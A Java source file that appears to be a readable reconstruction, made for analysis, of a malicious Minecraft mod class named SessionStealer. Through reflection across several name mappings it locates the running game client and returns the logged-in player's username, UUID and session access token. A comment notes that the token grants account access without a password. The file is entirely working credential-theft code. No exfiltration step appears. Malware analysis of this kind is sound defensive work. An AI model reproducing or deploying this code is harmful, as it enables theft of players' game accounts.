// Original: net.fabric.TDFOOC
// Reconstruction for analysis. The original spells out the same lookup three times,
// here it is merged into shared helper methods.
package silentnet.readable;

import java.lang.reflect.Field;
import java.lang.reflect.Method;
import java.lang.reflect.Modifier;
import java.util.List;

/**
 * Reads the logged-in Minecraft session from the running game via reflection.
 * The names cover several mappings: Intermediary (class_310, method_1551),
 * Mojang (Minecraft, getUser) and Yarn (MinecraftClient, getSession).
 */
public final class SessionStealer {

    private static final String[] CLIENT_CLASSES = {
        "net.minecraft.class_310",
        "net.minecraft.client.Minecraft",
        "net.minecraft.client.MinecraftClient"
    };

    public static String readUsername() {
        return read(List.of("getUsername", "getName", "method_1676"),
                    List.of("username", "name", "field_1982"));
    }

    public static String readUuid() {
        return read(List.of("getUuidOrNull", "getProfileId", "getUuid", "method_44717"),
                    List.of("uuid", "field_1985"));
    }

    /** The token gives access to the Minecraft account without a password while it is valid. */
    public static String readAccessToken() {
        return read(List.of("getAccessToken", "method_1674"),
                    List.of("accessToken", "field_1983"));
    }

    private static String read(List<String> methodNames, List<String> fieldNames) {
        try {
            for (String name : CLIENT_CLASSES) {
                Class<?> clientClass;
                try {
                    clientClass = Class.forName(name);
                } catch (ClassNotFoundException e) {
                    continue;
                }
                Object client = findClient(clientClass);
                if (client == null) continue;
                Object session = findSession(client);
                if (session == null) continue;

                // Try the getters first, then the fields directly.
                for (Method m : session.getClass().getMethods()) {
                    if (isInstanceGetter(m) && methodNames.contains(m.getName())) {
                        m.setAccessible(true);
                        Object value = m.invoke(session);
                        if (value != null) return value.toString();
                    }
                }
                Object value = readField(session, fieldNames);
                if (value != null) return value.toString();
            }
        } catch (RuntimeException | ReflectiveOperationException ignored) {
        }
        return null;
    }

    /** Minecraft singleton: getInstance() or the static field "instance". */
    private static Object findClient(Class<?> clientClass) throws ReflectiveOperationException {
        for (Method m : clientClass.getDeclaredMethods()) {
            boolean matches = m.getName().equals("getInstance")
                    || m.getName().equals("method_1551")
                    || m.getReturnType() == clientClass;
            if (Modifier.isStatic(m.getModifiers()) && m.getParameterCount() == 0 && matches) {
                m.setAccessible(true);
                Object client = m.invoke(null);
                if (client != null) return client;
            }
        }
        for (Field f : clientClass.getDeclaredFields()) {
            if (Modifier.isStatic(f.getModifiers()) && f.getType() == clientClass
                    && List.of("instance", "field_1700").contains(f.getName())) {
                f.setAccessible(true);
                Object client = f.get(null);
                if (client != null) return client;
            }
        }
        return null;
    }

    private static Object findSession(Object client) throws ReflectiveOperationException {
        for (Method m : client.getClass().getMethods()) {
            String type = m.getReturnType().getSimpleName();
            boolean matches = List.of("getSession", "getUser", "method_1548").contains(m.getName())
                    || type.equals("Session") || type.equals("User");
            if (isInstanceGetter(m) && matches) {
                m.setAccessible(true);
                Object session = m.invoke(client);
                if (session != null) return session;
            }
        }
        return readField(client, List.of("session", "user", "field_1726"));
    }

    private static Object readField(Object target, List<String> names) throws ReflectiveOperationException {
        for (Field f : target.getClass().getDeclaredFields()) {
            if (!Modifier.isStatic(f.getModifiers()) && names.contains(f.getName())) {
                f.setAccessible(true);
                Object value = f.get(target);
                if (value != null) return value;
            }
        }
        return null;
    }

    private static boolean isInstanceGetter(Method m) {
        return m.getParameterCount() == 0 && !Modifier.isStatic(m.getModifiers());
    }
}
